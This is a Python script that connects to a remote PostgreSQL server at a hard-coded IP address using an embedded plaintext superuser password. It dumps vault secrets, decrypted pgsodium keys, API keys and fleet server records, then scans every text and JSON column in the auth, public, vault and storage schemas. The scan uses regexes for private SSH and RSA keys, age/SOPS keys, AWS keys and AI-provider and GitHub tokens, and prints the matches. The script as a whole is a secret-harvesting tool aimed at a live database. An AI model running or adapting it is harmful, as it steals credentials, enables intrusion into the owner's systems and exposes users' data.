import pg8000.native as p
import re, time

HOST='13.52.106.222'; PORT=5432; USER='postgres'; PW='f2t-N&5C*7jr_sG'; DB='postgres'
T0=time.time(); DEADLINE=1200
CONN=[None]

def newconn():
    try:
        if CONN[0] is not None:
            CONN[0].close()
    except Exception: pass
    CONN[0]=p.Connection(user=USER,host=HOST,port=PORT,password=PW,database=DB,timeout=30)

def q(sql,timeout='30s'):
    last=None
    for attempt in (1,2,3):
        try:
            if CONN[0] is None: newconn()
            CONN[0].run("set statement_timeout = '%s'"%timeout)
            return CONN[0].run(sql)
        except Exception as e:
            last=e
            if 'InterfaceError' in type(e).__name__ or 'network' in str(e).lower() or 'closed' in str(e).lower():
                newconn(); time.sleep(1)
            else:
                raise
    raise last

def clean(s,n=3500):
    return re.sub(r'\s+',' ',str(s or ''))[:n]

def show(tag, rows, n=100, w=3500):
    print('=== %s (%d) ==='%(tag,len(rows)))
    for r in rows[:n]:
        print(tag+'\t'+'\t'.join(clean(v,w) for v in r))

try: show('PGSKEY_COLS', q("select column_name,data_type from information_schema.columns where table_schema='pgsodium' and table_name='key' order by ordinal_position"))
except Exception as e: print('ERR PGSKEY_COLS',str(e)[:150])
try: show('PGSKEY', q("select * from pgsodium.key",'15s'), 20, 500)
except Exception as e: print('ERR PGSKEY',str(e)[:150])
try: show('PGSKEYDEC', q("select * from pgsodium.decrypted_key",'15s'), 20, 500)
except Exception as e: print('ERR PGSKEYDEC',str(e)[:150])
try: show('VAULT_COLS', q("select column_name,data_type from information_schema.columns where table_schema='vault' and table_name='secrets' order by ordinal_position"))
except Exception as e: print('ERR VAULT_COLS',str(e)[:150])
try: show('VAULT_RAW', q("select id,name,left(secret,200),description from vault.secrets order by created_at desc",'15s'), 50, 300)
except Exception as e: print('ERR VAULT_RAW',str(e)[:150])
try: show('FLEET_COLS', q("select column_name,data_type from information_schema.columns where table_schema='public' and table_name='fleet_servers' order by ordinal_position"))
except Exception as e: print('ERR FLEET_COLS',str(e)[:150])
try: show('FLEET', q("select * from public.fleet_servers limit 40",'20s'), 40, 400)
except Exception as e: print('ERR FLEET',str(e)[:150])
try: show('APIKEYS_SAMPLE', q("select id,user_id,left(key,80),key_prefix,name,workspace_id,created_at,last_used from public.api_keys order by created_at desc limit 60",'25s'), 60, 200)
except Exception as e: print('ERR APIKEYS_SAMPLE',str(e)[:150])
try: show('CLUSTERSET', q("select * from public.cluster_settings",'15s'), 20, 500)
except Exception as e: print('ERR CLUSTERSET',str(e)[:150])
try: show('DESKTOPS_COLS', q("select column_name,data_type from information_schema.columns where table_schema='public' and table_name='desktops' order by ordinal_position"))
except Exception as e: print('ERR DESKTOPS_COLS',str(e)[:150])
try: show('FILES_COLS', q("select column_name,data_type from information_schema.columns where table_schema='public' and table_name='files' order by ordinal_position"))
except Exception as e: print('ERR FILES_COLS',str(e)[:150])

EXACTS = [
 ('AGE_SECRET', r'AGE-SECRET-KEY-1[A-Z0-9]{20,}'),
 ('SOPS_AGE',   r'SOPS_AGE_KEY[A-Z0-9_]*'),
 ('AGE_RECIP',  r'age1[0-9a-z]{50,}'),
 ('BOPSKEY',    r'bops-prod-ash-2026-11-27'),
 ('OPENSSH_KEY',r'-----BEGIN OPENSSH PRIVATE KEY-----[A-Za-z0-9+/=\s]{40,}'),
 ('PK_KEY',     r'-----BEGIN PRIVATE KEY-----[A-Za-z0-9+/=\s]{40,}'),
 ('RSA_KEY',    r'-----BEGIN RSA PRIVATE KEY-----[A-Za-z0-9+/=\s]{40,}'),
]
TARGET_COLS = [
 ('public','chat_threads','messages'),('public','api_logs','request_data'),('public','api_logs','response_data'),
 ('public','security_audit_log','metadata'),('public','security_audit_log','action'),
 ('public','fleet_events','metadata'),('public','fleet_events','message'),
 ('public','desktops','instance_details'),('public','files','storage_key'),
 ('public','templates','metadata'),('public','projects','metadata'),('public','profiles','metadata'),
 ('public','handles','metadata'),('public','screenshot_metadata','metadata'),
]
for (sch,tbl,col) in TARGET_COLS:
    if time.time()-T0>DEADLINE: print('DEADLINE_TARGET'); break
    ident='"%s"."%s"."%s"'%(sch,tbl,col); tblid='"%s"."%s"'%(sch,tbl)
    for cls,pat in EXACTS:
        try:
            cnt=q("select count(*) from %s where %s::text ~ '%s'"%(tblid,ident,pat),'60s')[0][0]
        except Exception as e:
            print('TSCANERR\t%s.%s.%s\t%s\t%s'%(sch,tbl,col,cls,str(e)[:100]))
            if 'does not exist' in str(e): break
            continue
        if not cnt: continue
        print('TCNT\t%s.%s.%s\t%s\t%s'%(sch,tbl,col,cls,cnt))
        try:
            rows=q("select substring(%s::text from '%s') from %s where %s::text ~ '%s' limit 10"%(ident,pat,tblid,ident,pat),'60s')
        except Exception as e:
            print('TSAMPERR\t%s.%s.%s\t%s\t%s'%(sch,tbl,col,cls,str(e)[:100])); continue
        for r in rows:
            s=clean(r[0],4000)
            if s: print('TSAMPLE\t%s.%s.%s\t%s\t%s'%(sch,tbl,col,cls,s))

PATTERNS=[('AGE_KEY',r'AGE-SECRET-KEY-1[A-Z0-9]{20,}'),('SOPS_AGE',r'SOPS_AGE_KEY'),
 ('AGE_PATH',r'sops/age/keys|keys\.txt'),('OPENSSH',r'BEGIN OPENSSH PRIVATE KEY'),
 ('PRIVKEY',r'BEGIN RSA PRIVATE KEY|BEGIN PRIVATE KEY'),('BOPSKEY',r'bops-prod-ash-2026-11-27'),
 ('DBURL',r'postgres(ql)?://[^ ]{8,120}'),('AWS',r'AKIA[0-9A-Z]{16}'),
 ('ANTH',r'sk-ant-api[0-9]{2}-[A-Za-z0-9_\-]{30,}'),('OAI',r'sk-proj-[A-Za-z0-9_\-]{30,}'),
 ('OR',r'sk-or-v1-[a-f0-9]{50,}'),('GHP',r'ghp_[A-Za-z0-9]{30,}'),
 ('AGE_RECIP',r'age1[0-9a-z]{50,}'),('SSH_URL',r'ssh-(rsa|ed25519) AAAA[A-Za-z0-9+/=]{60,}')]
ALLRE='|'.join('(?:%s)'%p[1] for p in PATTERNS)
cols=q("select table_schema,table_name,column_name,data_type from information_schema.columns where table_schema in ('auth','public','vault','pgsodium','storage') and data_type in ('text','character varying','jsonb','json') and table_name not like 'pg_%' order by table_schema,table_name,ordinal_position",'30s')
print('=== COLS',len(cols))
samples=set(); scanned=0
for (sch,tbl,col,dt) in cols:
    if time.time()-T0>DEADLINE: print('DEADLINE_COLS',scanned); break
    scanned+=1
    ident='"%s"."%s"."%s"'%(sch,tbl,col); tblid='"%s"."%s"'%(sch,tbl)
    to='90s' if tbl in ('api_logs','chat_threads','llm_usage') else '20s'
    try:
        cnt=q("select count(*) from %s where %s::text ~ '%s'"%(tblid,ident,ALLRE),to)[0][0]
    except Exception as e:
        print('SCANERR\t%s.%s.%s\t%s'%(sch,tbl,col,str(e)[:100])); continue
    if not cnt: continue
    print('COLCNT\t%s.%s.%s\t%s\t%s'%(sch,tbl,col,dt,cnt))
    for cls,pat in PATTERNS:
        try:
            pcnt=q("select count(*) from %s where %s::text ~ '%s'"%(tblid,ident,pat),'60s')[0][0]
        except Exception as e:
            print('PATERR\t%s.%s.%s\t%s\t%s'%(sch,tbl,col,cls,str(e)[:80])); continue
        if not pcnt: continue
        try:
            rows=q("select substring(%s::text from '(?i).{0,60}%s.{0,150}') from %s where %s::text ~ '%s' limit 5"%(ident,pat,tblid,ident,pat),'60s')
        except Exception as e:
            print('SAMPLEERR\t%s.%s.%s\t%s\t%s'%(sch,tbl,col,cls,str(e)[:80])); continue
        for r in rows:
            s=clean(r[0],300)
            if s and (cls,s) not in samples:
                samples.add((cls,s)); print('HIT\t%s.%s.%s\t%s\t%s\t%s'%(sch,tbl,col,cls,pcnt,s))
print('DONE2 scanned=%d elapsed=%d'%(scanned,int(time.time()-T0)))
